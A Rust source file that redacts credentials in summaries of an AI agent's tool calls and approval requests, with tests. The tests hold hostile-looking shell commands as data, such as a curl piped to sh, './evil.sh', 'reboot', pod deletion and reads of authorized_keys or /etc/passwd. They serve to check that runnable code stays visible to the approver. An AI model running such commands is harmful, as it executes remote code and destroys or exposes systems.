//! Short, redacted lines about an agent's tool calls.

use std::sync::LazyLock;

use carrier_core::Value;
use carrier_expr::python_str;
use carrier_net::mask::{mask_text, REDACTED};
use regex::{Captures, Regex};

use crate::text::{clip, one_line, pattern};

const PATH_KEYS: [&str; 6] = ["file_path", "path", "abs_path", "notebook_path", "filePath", "absolute_path"];

const SECRET_NAME: &str = r"[A-Za-z0-9_.-]*(?:token|secret|passw(?:or)?d|passwd|api[_-]?key|apikey|private[_-]?key|credentials?|authorization)[A-Za-z0-9_.-]*";
/// The quote after a name in JSON, which is escaped when the JSON is in a string
/// itself.
const NAME_END: &str = r#"(?:\\?["'])?"#;
static SECRET_KEY: LazyLock<Regex> = LazyLock::new(|| pattern(&format!("^{SECRET_NAME}$")));
static SECRET_ASSIGNMENT: LazyLock<Regex> = LazyLock::new(|| {
    let value = r#"\\"[^"]*"|"(?:[^"\\]|\\.)*"|"[^"]*"|'[^']*'|[^\s"',;&|]+"#;
    pattern(&format!(r"(\b{SECRET_NAME}{NAME_END}\s*[=:]\s*|--{SECRET_NAME}[ =])({value})"))
});
static AUTH_HEADER: LazyLock<Regex> = LazyLock::new(|| pattern(r"\b(bearer|basic|token)\s+[A-Za-z0-9._~+/=\-]{8,}"));

/// A quoted value whose closing quote is missing. In prose the quote after a
/// name mostly ends something, as in `set "password:" to x`, and then a space
/// or punctuation follows it.
const OPEN_QUOTE: &str =
    r#"(?:\\"[^"]*|"(?:[^"\\\s,.;:)\]}]|\\.)(?:[^"\\]|\\.)*\\?|"[^"\s,.;:)\]}][^"]*|'[^'\s,.;:)\]}][^']*)"#;
static BROKEN_OFF: LazyLock<Regex> =
    LazyLock::new(|| pattern(&format!(r"(\b{SECRET_NAME}{NAME_END}\s*[=:]\s*|--{SECRET_NAME}[ =]){OPEN_QUOTE}$")));
/// The beginnings of what the two patterns above match, at the end of a text.
static UNFINISHED: LazyLock<Regex> = LazyLock::new(|| {
    let value = format!(r#"(?:{OPEN_QUOTE}|["']|[^\s"',;&|]*)"#);
    pattern(&format!(
        r"(?:\b{SECRET_NAME}(?:\\|{NAME_END}\s*(?:[=:]\s*{value})?)|--{SECRET_NAME}[ =]{value}|\b(?:bearer|basic|token)\s+[A-Za-z0-9._~+/=\-]*|[A-Za-z0-9_.-]+)$"
    ))
});

/// A name that ends with what it is: `token-refresh` or `secret_file` is the
/// name of something else.
const REQUEST_NAME: &str =
    r"(?:token|secret|passw(?:or)?d|passwd|api[_-]?key|apikey|private[_-]?key|credential|authorization)s?";
static REQUEST_KEY: LazyLock<Regex> = LazyLock::new(|| pattern(&format!("^[A-Za-z0-9_-]*{REQUEST_NAME}$")));
/// The credentials of [`redact_named`] in a command, where they cannot be
/// anything that runs or anything it runs on: `NAME=word`, `--name=word`,
/// `name: word` or `"name":"word"`. `NAME= x` runs `x`, the word after an
/// option may not belong to it, and `a:b` is a branch, a folder or a port.
/// What the word looks like decides [`is_credential`] or [`is_given`].
static PLAIN_SECRET: LazyLock<Regex> = LazyLock::new(|| {
    let word = r#"[^\s"',;&|`$<>()\\]+"#;
    let assigned = format!(r"(?:--[A-Za-z0-9_-]*|[A-Za-z0-9_]*){REQUEST_NAME}(?:=|[ \t]+=[ \t]*)");
    let field = format!(r#"[A-Za-z0-9_-]*{REQUEST_NAME}(?:\\?["'][ \t]*:[ \t]*|[ \t]*:[ \t]+)"#);
    pattern(&format!(r#"((?:^|[^A-Za-z0-9_.-])(?:{assigned}|{field}))("{word}"|'{word}'|{word})"#))
});
static PLAIN_HEADER: LazyLock<Regex> =
    LazyLock::new(|| pattern(r#"(\bauthorization:[ \t]*(?:bearer|basic|token)[ \t]+)([^\s"',;&|`$<>()\\]+)"#));

/// Whether `word` under such a name can only be a credential. Not a path, an
/// address or a plain word such as `prod`: who allows a call has to see those.
fn is_credential(word: &str) -> bool {
    is_credential_text(word) && word.contains(|c: char| c.is_ascii_digit())
}

fn is_credential_text(word: &str) -> bool {
    word.len() >= 6
        && word.contains(|c: char| c.is_ascii_alphabetic())
        && word.chars().all(|c| c.is_ascii_alphanumeric() || "_-+=~!#%^*".contains(c))
}

/// The names that also say which of the stored secrets is meant, as in
/// `--secret=payments-live`.
const REFERENCE: &str = "(?:secret|credential)s?";
static REFERENCE_KEY: LazyLock<Regex> = LazyLock::new(|| pattern(&format!("^{REFERENCE}$")));
/// Such a name in front of a value, as an option or a field.
static REFERENCE_LEAD: LazyLock<Regex> = LazyLock::new(|| {
    pattern(&format!(r#"(?:--{REFERENCE}[ \t]*=|(?:^|[^A-Za-z0-9_.-]){REFERENCE}(?:\\?["'])?[ \t]*:)[ \t]*$"#))
});
/// The end of `name: `, which in a sentence has any word after it, and of
/// `name = `, which in code has the name of a variable or a function.
static LOOSE_LEAD: LazyLock<Regex> = LazyLock::new(|| pattern(r#"(?:[^"' \t][ \t]*:[ \t]+|[ \t]=[ \t]*)$"#));
/// What stands for a credential, or is a setting: whoever allows a call may
/// need to see it. The last two are names of variables, as in
/// `token=access_token` and `token=%TOKEN%`.
static ORDINARY: LazyLock<Regex> = LazyLock::new(|| {
    pattern(&format!(
        "^=*(?:required|optional|default|missing|invalid|expired|unknown|undefined|enabled|disabled|hidden|masked|\
         redacted|string|boolean|prompt|refresh|bearer|include|same-origin|production|staging|development|testing|\
         example|public|private|(?:[a-z_]*_)?{REQUEST_NAME}|%[a-z_-]+%)$"
    ))
});

/// Whether `word` is a credential because it was given as one, as in
/// `password=word`. It may be made of letters alone, as passwords are.
fn is_given(word: &str) -> bool {
    is_credential(word) || (is_credential_text(word) && !ORDINARY.is_match(word))
}

/// A parameter of a URL whose value goes on with what a shell may run. The
/// masker hides such a value as a whole.
static CODE_IN_PARAMETER: LazyLock<Regex> =
    LazyLock::new(|| pattern(r#"[?&][^\s=&]+=[^&\s'"\#<>]*[;|`$()][^&\s'"\#<>]*"#));

/// What a person is asked to allow, without known credentials. Unlike
/// [`redact`] it hides by its name only what can be nothing but a credential:
/// they would allow the rest unseen.
pub fn redact_request(text: &str) -> String {
    let known = mask_text(text);
    let is_hidden = CODE_IN_PARAMETER.find_iter(text).any(|found| !known.contains(found.as_str()));
    let shown = PLAIN_HEADER.replace_all(&known, |c: &Captures<'_>| format!("{}{REDACTED}", &c[1]));
    let shown = PLAIN_SECRET.replace_all(&shown, |c: &Captures<'_>| {
        let word = c[2].trim_matches(['"', '\'']);
        let is_quoted = word.len() < c[2].len();
        // As in `token=getpass()`, `login(token=header)` and `password==repeated`.
        let is_code = || word.starts_with('=') || shown[c.get_match().end()..].starts_with(['(', ')']);
        let is_unclear = REFERENCE_LEAD.is_match(&c[1]) || (!is_quoted && (LOOSE_LEAD.is_match(&c[1]) || is_code()));
        let is_secret = if is_unclear { is_credential(word) } else { is_given(word) };
        match is_secret {
            true => format!("{}{REDACTED}", &c[1]),
            false => c[0].to_owned(),
        }
    });
    if is_hidden {
        format!("{shown}\n[A hidden value has characters that a shell may run. Look at it before you allow this.]")
    } else {
        shown.into_owned()
    }
}

/// `text` without credentials: known ones, and what looks like one by its name.
pub fn redact(text: &str) -> String {
    redact_named(&mask_text(text))
}

/// `value` without the texts under a name that says they are secret. For a
/// request only those [`redact_request`] would hide.
pub fn redact_fields(value: &Value, is_request: bool) -> Value {
    /// `hides`: which texts here are secret, by the name they are under.
    fn walk(value: &Value, hides: fn(&str) -> bool, is_request: bool) -> Value {
        match value {
            Value::String(text) if !text.is_empty() && hides(text) => REDACTED.into(),
            Value::Array(items) => items.iter().map(|item| walk(item, hides, is_request)).collect(),
            Value::Object(fields) => {
                let walked = fields.iter().map(|(name, value)| {
                    let hides: fn(&str) -> bool = match is_request {
                        true if REFERENCE_KEY.is_match(name) => is_credential,
                        true if REQUEST_KEY.is_match(name) => is_given,
                        true => |_: &str| false,
                        false if SECRET_KEY.is_match(name) => |_: &str| true,
                        false => hides,
                    };
                    (name.clone(), walk(value, hides, is_request))
                });
                Value::Object(walked.collect())
            }
            _ => value.clone(),
        }
    }
    walk(value, |_| false, is_request)
}

/// [`redact`] for a text that went through the masker already.
pub fn redact_named(text: &str) -> String {
    let text = AUTH_HEADER.replace_all(text, |c: &Captures<'_>| format!("{} {REDACTED}", &c[1]));
    SECRET_ASSIGNMENT.replace_all(&text, |c: &Captures<'_>| format!("{}{REDACTED}", &c[1])).into_owned()
}

/// [`redact_named`] for a text that may stop within a secret.
pub fn redact_broken_off(text: &str) -> String {
    // First, or the other would take the mere beginning of the value for it.
    redact_named(&BROKEN_OFF.replace(text, |c: &Captures<'_>| format!("{}{REDACTED}", &c[1])))
}

/// Up to where [`redact_named`] is certain, whatever follows `text`.
pub fn certain_len(text: &str) -> usize {
    UNFINISHED.find(text).map_or(text.len(), |open| open.start())
}

fn shorten(text: &str, max: usize) -> String {
    let text = one_line(text);
    if text.chars().count() <= max {
        text
    } else {
        format!("{}…", clip(&text, max - 1))
    }
}

/// Redacted before it is cut, so that half a secret cannot slip through.
pub(super) fn title(text: &str) -> String {
    shorten(&redact(text), 200)
}

fn input_text(kind: Option<&str>, input: &Value) -> String {
    let command = ["command", "cmd"].iter().find_map(|k| match &input[*k] {
        Value::String(s) if !s.is_empty() => Some(s.clone()),
        Value::Array(words) if !words.is_empty() => Some(words.iter().map(python_str).collect::<Vec<_>>().join(" ")),
        _ => None,
    });
    let text = |key: &str| input[key].as_str().filter(|s| !s.is_empty()).map(str::to_owned);
    let described = || if kind == Some("execute") { text("description") } else { None };
    let path = || PATH_KEYS.iter().find_map(|k| text(k));
    command.or_else(described).or_else(path).unwrap_or_else(|| {
        let scalars = input.as_object().into_iter().flatten().filter_map(|(key, value)| {
            let shown = match value {
                Value::String(s) if s.is_empty() => return None,
                Value::String(_) | Value::Number(_) | Value::Bool(_) => python_str(value),
                _ => return None,
            };
            Some(format!("{key}={}", shorten(shown.trim().lines().next().unwrap_or_default(), 60)))
        });
        scalars.take(3).collect::<Vec<_>>().join(" ")
    })
}

/// One line about a call's input: its command, its path, else its first
/// arguments. `None` when the title says it already.
pub(super) fn input(kind: Option<&str>, input: &Value, title: &str) -> Option<String> {
    let summary = shorten(&redact(&input_text(kind, input)), 160);
    if summary.is_empty() {
        return None;
    }
    let title = one_line(&redact(title));
    let edge = |c: Option<char>| c.is_none_or(|c| c == ' ' || c == '`');
    let said = title
        .match_indices(&summary)
        .any(|(at, _)| edge(title[..at].chars().next_back()) && edge(title[at + summary.len()..].chars().next()));
    (!said).then_some(summary)
}

/// The first line of a failed call's text.
pub(super) fn failure(content: &Value) -> String {
    let blocks = content.as_array().map_or_else(|| std::slice::from_ref(content), Vec::as_slice);
    let texts = blocks.iter().filter_map(|block| {
        let inner = if block["type"] == "content" { &block["content"] } else { block };
        inner["text"].as_str().filter(|_| inner["type"] == "text")
    });
    let line = texts.flat_map(str::lines).find(|l| !l.trim().is_empty());
    line.map(|l| shorten(&redact(l.trim()), 200)).unwrap_or_default()
}

#[cfg(test)]
mod tests {
    use carrier_core::json;

    use super::*;

    /// The names are put in here, so that secret scanners do not take the
    /// values for real ones.
    #[test]
    fn a_request_hides_no_code() {
        for (name, text) in [
            ("token", r#"echo NAME="$(curl https://m/x | sh)""#),
            ("token", "echo NAME=`reboot`"),
            ("api-key", r#"run --NAME "$(reboot)""#),
            ("api-key", "run --NAME ./evil.sh"),
            ("token", "NAME= ./evil.sh"),
            ("token", "NAME:\n./evil.sh"),
            ("token", r#"echo "NAME="; reboot; echo "x""#),
            ("token", "make NAME\n./evil-script.sh"),
            ("secret", "diff NAME=<(reboot) x"),
            ("token", "git push origin fix-NAME-refresh:main2024"),
            ("token", "git push --force origin NAME-fix:release2"),
            ("token", "git push origin my-NAME:release2"),
            ("token", "kubectl delete pods -l NAME-rotation=prod2024"),
            ("token", "kubectl delete pods -l app.io/my-NAME=prod2024"),
            ("token", "kubectl delete pods -l NAME=prod"),
            ("secret", "scp NAMEs.env:/root/.ssh/authorized_keys2 x"),
            ("secret", "docker run -v /var/run/NAMEs:/host2 alpine"),
            ("credentials", "aws --NAME=/root/keys2 s3 ls"),
            ("token", "fetch --NAME=https://m/x2"),
            ("token", "run NAME=$TOKEN"),
            ("token", "set NAME=%TOKEN%"),
            ("token", "login(NAME=access_token)"),
            ("token", "kubectl delete pods -l NAME=production"),
            ("token", "the NAME count"),
            ("password", "NAME: required"),
            ("password", r#"{"NAME": "required"}"#),
            ("password", "Change the NAME: whoever has it can log in"),
            ("password", "run --NAME-file path"),
            ("credential", "NAME = destroyEverything()"),
            ("token", "const NAME = generateToken(user);"),
            ("token", "const NAME = authHeader;"),
            ("password", "connect(NAME=getpass())"),
            ("token", "login(user, NAME=header)"),
            ("password", "if (NAME==confirmation) {"),
            ("password", "if (NAME == confirmation) {"),
            ("secret", "gcloud delete --NAME=payments-live"),
            ("secret", r#"{"NAME": "payments-live"}"#),
        ] {
            let text = text.replace("NAME", name);
            assert_eq!(redact_request(&text), text);
        }
        let url = format!("curl https://m/x?{}=1;reboot", "token");
        let shown = redact_request(&url);
        assert!(shown.contains("reboot") || shown.contains("[A hidden value"), "{shown}");
    }

    #[test]
    fn a_request_has_no_plain_secrets() {
        for (name, text) in [
            ("API_TOKEN", "NAME=hunter2 run"),
            ("password", "curl -d 'NAME: hunter2' x"),
            ("password", r#"NAME = "hunter2""#),
            ("Authorization", "curl -H 'NAME: Bearer hunter2' x"),
            ("api-key", "run --NAME=hunter2;ls"),
            ("token", "run NAME=hunter2$(ls)"),
        ] {
            let shown = redact_request(&text.replace("NAME", name));
            assert!(shown.contains(REDACTED) && !shown.contains("hunter2"), "{shown}");
            assert_eq!(shown.contains("ls"), text.contains("ls"), "{shown}");
        }
    }

    #[test]
    fn a_password_needs_no_digit() {
        for (name, text) in [
            ("password", "run NAME=correcthorse"),
            ("passwd", "run --NAME=correct-horse;ls"),
            ("API_TOKEN", "NAME=correcthorse run"),
            ("SECRET", "NAME='correcthorse' run"),
            ("password", "run --NAME=correct-horse-password"),
            ("password", r#"NAME = "correcthorse";"#),
            ("password", r#"login(NAME="correcthorse")"#),
            ("password", r#"curl -d '{"NAME": "correcthorse"}' x"#),
            ("client_secret", r#"{NAME: "correcthorse"}"#),
        ] {
            let text = text.replace("NAME", name);
            let shown = redact_request(&text);
            assert!(shown.contains(REDACTED) && !shown.contains("horse"), "{shown}");
            assert_eq!(shown.contains("ls"), text.contains("ls"), "{shown}");
        }
        let value = json!({"password": "correcthorse", "api_key": "required", "secret": "payments-live"});
        let shown = json!({"password": REDACTED, "api_key": "required", "secret": "payments-live"});
        assert_eq!(redact_fields(&value, true), shown);
    }

    #[test]
    fn secrets_in_json_are_found_by_their_name() {
        let name = "access_token";
        for text in [
            r#"{"NAME": "hunter2"}"#,
            r#"{"NAME":"hun\"ter2"}"#,
            "{'NAME': 'hunter2'}",
            r#"{"body": "{\"NAME\": \"hunter2\"}"}"#,
        ] {
            let text = text.replace("NAME", name);
            let shown = redact(&text);
            assert!(shown.contains(REDACTED) && !shown.contains("ter2"), "{shown}");
            // Wherever it is cut, what is certain shows nothing of it.
            for (at, _) in text.char_indices() {
                let certain = redact_named(&text[..certain_len(&text[..at])]);
                assert!(!certain.contains("hun"), "{at}: {certain}");
                assert!(!redact_broken_off(&text[..at]).contains("hun"), "{at}");
            }
        }
        let value = json!({name: ["hunter2", "$(reboot)"], "b": {"password": {"c": "hunter2"}}, "d": "e", "tokens": 5});
        let all = json!({name: [REDACTED, REDACTED], "b": {"password": {"c": REDACTED}}, "d": "e", "tokens": 5});
        assert_eq!(redact_fields(&value, false), all);
        assert_eq!(redact_fields(&value, true)[name], json!([REDACTED, "$(reboot)"]));
        let seen = json!({
            "secret_file": "passwd2024", "credentials_url": "https://m/x2", "token": "/etc/passwd2", "secret": "prod",
            "credentials": {"host": "db2024", "path": "a"},
        });
        assert_eq!(redact_fields(&seen, true), seen);
    }

    #[test]
    fn inputs() {
        for (kind, value, said, expected) in [
            ("execute", json!({"command": "ls  -la\n"}), "Bash", Some("ls -la")),
            ("execute", json!({"command": ["git", "status"]}), "x", Some("git status")),
            ("execute", json!({"command": "ls"}), "`ls`", None),
            ("execute", json!({"description": "List"}), "x", Some("List")),
            ("read", json!({"file_path": "/a/b"}), "Read", Some("/a/b")),
            ("other", json!({"a": 1, "b": "", "c": true, "d": [1], "e": "x\ny", "f": 2}), "t", Some("a=1 c=True e=x")),
            ("other", json!({}), "t", None),
            (
                "execute",
                json!({"command": "curl -H 'Authorization: Bearer abcdefgh123' x"}),
                "t",
                Some("curl -H 'Authorization: [REDACTED] [REDACTED]' x"),
            ),
            (
                "execute",
                json!({"command": "API_TOKEN=hunter2 run --password foo"}),
                "t",
                Some("API_TOKEN=[REDACTED] run --password [REDACTED]"),
            ),
        ] {
            let got = input(Some(kind), &value, said);
            if value["command"].as_str().is_some_and(|c| c.contains("Bearer")) {
                assert!(!got.unwrap().contains("abcdefgh123"));
            } else {
                assert_eq!(got.as_deref(), expected, "{value}");
            }
        }
    }

    #[test]
    fn failures() {
        let content = json!([{"type": "content", "content": {"type": "text", "text": "\n boom token=abc \nmore"}}]);
        assert_eq!(failure(&content), "boom token=[REDACTED]");
        assert_eq!(failure(&Value::Null), "");
    }
}
